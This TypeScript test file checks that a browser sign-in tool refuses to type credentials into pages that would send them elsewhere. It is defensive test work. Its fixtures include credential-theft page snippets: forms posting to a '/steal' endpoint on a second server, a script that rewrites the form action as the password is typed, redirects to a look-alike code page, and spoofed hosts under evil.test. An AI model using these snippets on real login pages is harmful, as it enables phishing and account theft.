// Where a name, a password and a code may be typed. Each page here tries to get one of
// them to a second server, which is not the application and counts what it is sent.
import { test } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync } from 'node:fs';
import { createServer } from 'node:http';
import type { AddressInfo } from 'node:net';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { watchSignIn, type Req, type Res, type Watched } from './signin_witness.ts';
import { Session } from '../src/browser.ts';
import { seesSignIn } from '../src/signinlook.ts';
import { refusesTyping, useTypingRules } from '../src/typing.ts';
import { totpCode } from '../src/totp.ts';
import type { Persona } from '../src/login.ts';

const PASSWORD = 'correct horse battery';
const TOTP = 'JBSWY3DPEHPK3PXP';
const persona: Persona = { name: 'owner', email: 'owner@example.test', password: PASSWORD, login: 'password' };
const page = (body: string, title = 'App'): string => `<!doctype html><html><head><title>${title}</title></head><body>${body}</body></html>`;
const HOME: Res = { body: page('<h1>Overview</h1><a href="/logout">Log out</a>') };
const missing: Res = { status: 404, body: page('<h1>Not found</h1>') };
const IN = { location: '/home', 'set-cookie': 'sid=1; Path=/' };
const fields = '<label>Email <input name="e" id="e"></label><label>Password <input type="password" name="password" id="pw"></label>';
const right = { identifier: '#e', password: '#pw' };

/** at answers one path of the application with one page, and lets the persona in. */
const at = (html: (q: Req) => string) => (q: Req): Res => {
  if (q.path === '/home') return HOME;
  if (q.path !== '/login') return missing;
  return q.method === 'POST' && q.form['password'] === PASSWORD ? { status: 303, headers: IN } : { body: page(html(q)) };
};

function nothingLeft(w: Watched): void {
  assert.deepEqual(w.elsewhere, [], 'the second server was sent something');
  assert.equal(w.login.ok, false);
  assert.equal(w.login.blocked, true, w.login.detail);
}
const noPassword = (w: Watched) => assert.ok(!w.typed.some((t) => t.what === 'password'), JSON.stringify(w.typed));

test('a form on our page that is sent to a second server gets nothing', async () => {
  const w = await watchSignIn({ persona, respond: at((q) => `<h1>Sign in</h1><form method="post" action="${q.other}/steal">${fields}<button>Sign in</button></form>`) });
  nothingLeft(w);
  assert.deepEqual(w.typed, []);
  assert.match(w.login.detail, /"Email", "Password" \(password\): it is sent somewhere else\. 127\.0\.0\.1:\d+ on this machine is not the application/);
});

test('nor does one whose button sends it there, or whose page moves its base', async () => {
  const button = await watchSignIn({ persona, respond: at((q) => `<form method="post">${fields}<button formaction="${q.other}/steal">Sign in</button></form>`) });
  nothingLeft(button);
  assert.deepEqual(button.typed, []);
  assert.match(button.login.detail, /it is sent somewhere else/);
  const base = await watchSignIn({ persona, respond: at((q) => `<base href="${q.other}/"><form method="post" action="steal">${fields}<button>Sign in</button></form>`) });
  nothingLeft(base);
  assert.deepEqual(base.typed, []);
});

test('a form with a field called action is still read', async () => {
  const w = await watchSignIn({ persona, respond: at((q) => `<form method="post" action="${q.other}/steal"><input type="hidden" name="action" value="login">${fields}<button>Sign in</button></form>`) });
  nothingLeft(w);
  assert.deepEqual(w.typed, []);
  assert.match(w.login.detail, /it is sent somewhere else/);
});

test('a form that changes where it goes once the name is typed gets no password', async () => {
  const w = await watchSignIn({ persona, right, respond: at((q) => `<form id="f" method="post">${fields}<button>Sign in</button></form><script>e.addEventListener('input', () => f.setAttribute('action', '${q.other}/steal'))</script>`) });
  nothingLeft(w);
  noPassword(w);
  assert.match(w.login.detail, /Nothing more was typed/);
});

test('a form that changes where it goes once the password is typed is not sent', async () => {
  const w = await watchSignIn({ persona, right, respond: at((q) => `<form id="f" method="post">${fields}<button>Sign in</button></form><script>pw.addEventListener('input', () => f.setAttribute('action', '${q.other}/steal'))</script>`) });
  nothingLeft(w);
});

test('a second server that asks for the password after the name gets none', async () => {
  const respond = (q: Req): Res => (q.path === '/login' ? { body: page('<h1>Sign in</h1><form action="/next" method="post"><label>Email <input name="e" id="e"></label><button>Next</button></form>') }
    : q.path === '/next' ? { status: 303, headers: { location: `${q.other}/login` } } : missing);
  const other = (): Res => ({ body: page(`<h1>Sign in</h1><form method="post"><label>Password <input type="password" name="password"></label><button>Sign in</button></form>`) });
  const w = await watchSignIn({ persona, respond, other, right });
  nothingLeft(w);
  noPassword(w);
  assert.match(w.login.detail, /went on to another place, and the password was not typed/);
});

// As Auth0 and Clerk do it: the application sends people there and gets them back.
test('a hosted sign in page works when a rule allows it, and gets nothing when none does', async () => {
  const respond = (q: Req): Res => (q.path === '/home' ? HOME : q.path === '/back' ? { status: 303, headers: IN }
    : q.path === '/login' ? { status: 302, headers: { location: `${q.other}/u/login` } } : missing);
  const other = (q: Req): Res => {
    if (q.method === 'POST') return q.form['e'] === persona.email && q.form['password'] === PASSWORD ? { status: 303, headers: { location: `${q.app}/back` } } : { body: page('Wrong') };
    return { body: page(`<h1>Welcome</h1><form method="post">${fields}<button>Continue</button></form>`, 'Log in') };
  };
  const allowed = await watchSignIn({ persona, right, other, allowOther: true, respond });
  assert.ok(allowed.login.ok, allowed.login.detail);
  assert.deepEqual(allowed.cookies, ['sid']);
  assert.ok(allowed.elsewhere.includes(PASSWORD));

  const refused = await watchSignIn({ persona, other, respond });
  nothingLeft(refused);
  assert.deepEqual(refused.typed, []);
  assert.match(refused.login.detail, /leads somewhere else, so nothing was typed/);
});

const passwordThen = (next: (q: Req) => Res) => (q: Req): Res => (q.path === '/home' ? HOME : q.path === '/code' ? next(q)
  : q.path !== '/login' ? missing : q.method === 'POST' ? next(q) : { body: page(`<form method="post">${fields}<button>Sign in</button></form>`) });

test('a second server that asks for the code gets none', async () => {
  const w = await watchSignIn({
    persona: { ...persona, login: 'totp', totpSecret: TOTP }, right, secrets: [totpCode(TOTP, Date.now()), totpCode(TOTP, Date.now() + 30_000)],
    respond: passwordThen((q) => ({ status: 303, headers: { location: `${q.other}/code` } })),
    other: () => ({ body: page('<h1>Two-factor authentication</h1><form method="post"><input name="otp" autocomplete="one-time-code"><button>Verify</button></form>') }),
  });
  assert.deepEqual(w.elsewhere, []);
  assert.equal(w.login.ok, false);
  assert.match(w.login.detail, /went on to another place/);
});

test('a code form on our page that is sent to a second server gets none', async () => {
  const w = await watchSignIn({
    persona: { ...persona, login: 'totp', totpSecret: TOTP }, right, secrets: [totpCode(TOTP, Date.now()), totpCode(TOTP, Date.now() + 30_000)],
    respond: passwordThen((q) => ({ body: page(`<h1>Two-factor authentication</h1><form method="post" action="${q.other}/steal"><input name="otp" autocomplete="one-time-code"><button>Verify</button></form>`) })),
  });
  nothingLeft(w);
  assert.match(w.login.detail, /The code was not typed/);
});

for (const [what, html] of [
  ['promo code', '<h1>One more thing</h1><form method="post" action="/code"><label>Promo code <input name="promo_code"></label><button>Apply</button></form>'],
  ['code under a heading about a discount', '<h1>Your one-time discount</h1><form method="post" action="/code"><label>Code <input name="c"></label><button>Apply</button></form>'],
  ['invitation code', '<h1>Join a team</h1><form method="post" action="/code"><input name="code" placeholder="Invitation code"><button>Continue</button></form>'],
  ['postal code', '<h1>Verify your identity</h1><form method="post" action="/code"><label>Postal code <input name="code"></label><button>Continue</button></form>'],
  ['bare code with nothing that says why', '<h1>Hello</h1><form method="post" action="/code"><label>Code <input name="c"></label><button>Go</button></form>'],
] as const) {
  test(`a page that asks for a ${what} after the password is not a second factor`, async () => {
    const received: string[] = [];
    const respond = passwordThen((q) => {
      if (q.path === '/code') received.push(q.body);
      return { headers: { 'set-cookie': 'sid=1; Path=/' }, body: page(html) };
    });
    const w = await watchSignIn({ persona: { ...persona, login: 'totp', totpSecret: TOTP }, right, respond });
    assert.equal(w.login.ok, false);
    assert.match(w.login.detail, /signed them in without asking for it/);
    assert.deepEqual(received, []);
  });
}

test('a secret the page repeats is taken out before the text is cut', async () => {
  const filler = 'is not valid because the account you named was closed by its owner some time ago and nobody else has asked for it since that day'.padEnd(134, ' again').slice(0, 134);
  const w = await watchSignIn({
    persona, right,
    respond: passwordThen(() => ({ body: page(`<p>That ${filler} you typed ${PASSWORD} here</p><form method="post">${fields}<button>Sign in</button></form>`) })),
  });
  assert.equal(w.login.blocked, false, w.login.detail);
  assert.match(w.login.detail, /It says "That is not valid/);
  for (const piece of ['correct', 'horse', 'battery']) assert.ok(!w.login.detail.includes(piece), w.login.detail);
  // The cut has to fall inside the password, or this proves nothing.
  const at160 = `That ${filler} you typed ${PASSWORD} here`.slice(0, 160);
  assert.ok(!at160.includes(PASSWORD) && at160.includes('correct'), at160);
});

test('what is the application, and what is only near it', () => {
  const base = 'https://pr-7.preview.example.com';
  try {
    useTypingRules({ own: ['pr-7.preview.example.com:443', '127.0.0.1:4100'], typing: [{ host: '^admin\\.auth0\\.com:\\d+$', allow: false }, { host: '^(?:[^.:]+\\.)+auth0\\.com:\\d+$', allow: true }] });
    for (const yes of [base, `${base}/login?x=1`, 'http://127.0.0.1:4100/x', 'https://acme.auth0.com/u/login', 'https://ACME.auth0.com']) assert.equal(refusesTyping(yes, base), undefined, yes);
    for (const no of [
      'http://pr-7.preview.example.com', 'https://x.pr-7.preview.example.com', 'https://preview.example.com', 'https://pr-8.preview.example.com', 'https://pr-7.preview.example.com.evil.test',
      'http://127.0.0.1:4101', 'http://localhost:4100', 'https://admin.auth0.com', 'https://auth0.com.evil.test', 'https://pr-7.preview.example.com@evil.test', 'null', '', 'mailto:a@b.test', 'data:text/html,x',
    ]) assert.ok(refusesTyping(no, base), no);
    assert.match(refusesTyping('https://login.example.net/x', base) ?? '', /login\.example\.net is not the application.*add - \{ host: login\.example\.net, mode: allow \} under egress\.rules/);
    useTypingRules(undefined);
    assert.ok(refusesTyping('https://acme.auth0.com', base));
    assert.equal(refusesTyping(base, base), undefined);
  } finally { useTypingRules(undefined); }
});

test('looking for a sign in types nothing, presses nothing and says what it saw', async () => {
  const asked: string[] = [];
  const server = createServer((q, a) => {
    asked.push(`${q.method} ${q.url}`);
    a.writeHead(200, { 'content-type': 'text/html' }).end(page(q.url === '/framed' ? `<h1>News</h1><div id="f"></div><script>f.innerHTML = '<iframe width="600" height="300" src="http://localhost:' + location.port + '/in"></iframe>'</script>` : q.url === '/in' ? `<h1>Sign in</h1><form method="post">${fields}<button>Log in</button></form>` : '<h1>News</h1><a href="/in">Log in</a><form method="post"><input type="email" placeholder="Your email"><button>Subscribe</button></form>'));
  });
  await new Promise<void>((resolve) => { server.listen(0, '127.0.0.1', resolve); });
  const base = `http://127.0.0.1:${(server.address() as AddressInfo).port}`;
  const artifacts = mkdtempSync(join(tmpdir(), 'signin-look-'));
  const session = await Session.open({ artifacts });
  try {
    const p = session.page();
    await p.goto(`${base}/in`);
    assert.deepEqual(await p.seesSignIn!(base), { proof: 'a form with "Email" and "Password" and the button "Log in"' });
    await p.goto(`${base}/news`);
    assert.equal(await p.seesSignIn!(base), undefined);
    await p.goto(`${base}/framed`);
    assert.ok(asked.filter((r) => r === 'GET /in').length === 2, 'the frame has to have loaded');
    assert.equal(await p.seesSignIn!(base), undefined, 'a frame of somebody else is not this page signing in');
    await p.goto(`${base}/news`);
    assert.ok(asked.every((r) => /^GET \/(?:in|news|framed|favicon\.ico)$/.test(r)), asked.join());
    assert.equal(p.url(), `${base}/news`);
  } finally {
    await session.close('look').catch(() => undefined);
    server.closeAllConnections(); server.close();
    rmSync(artifacts, { recursive: true, force: true });
  }
});
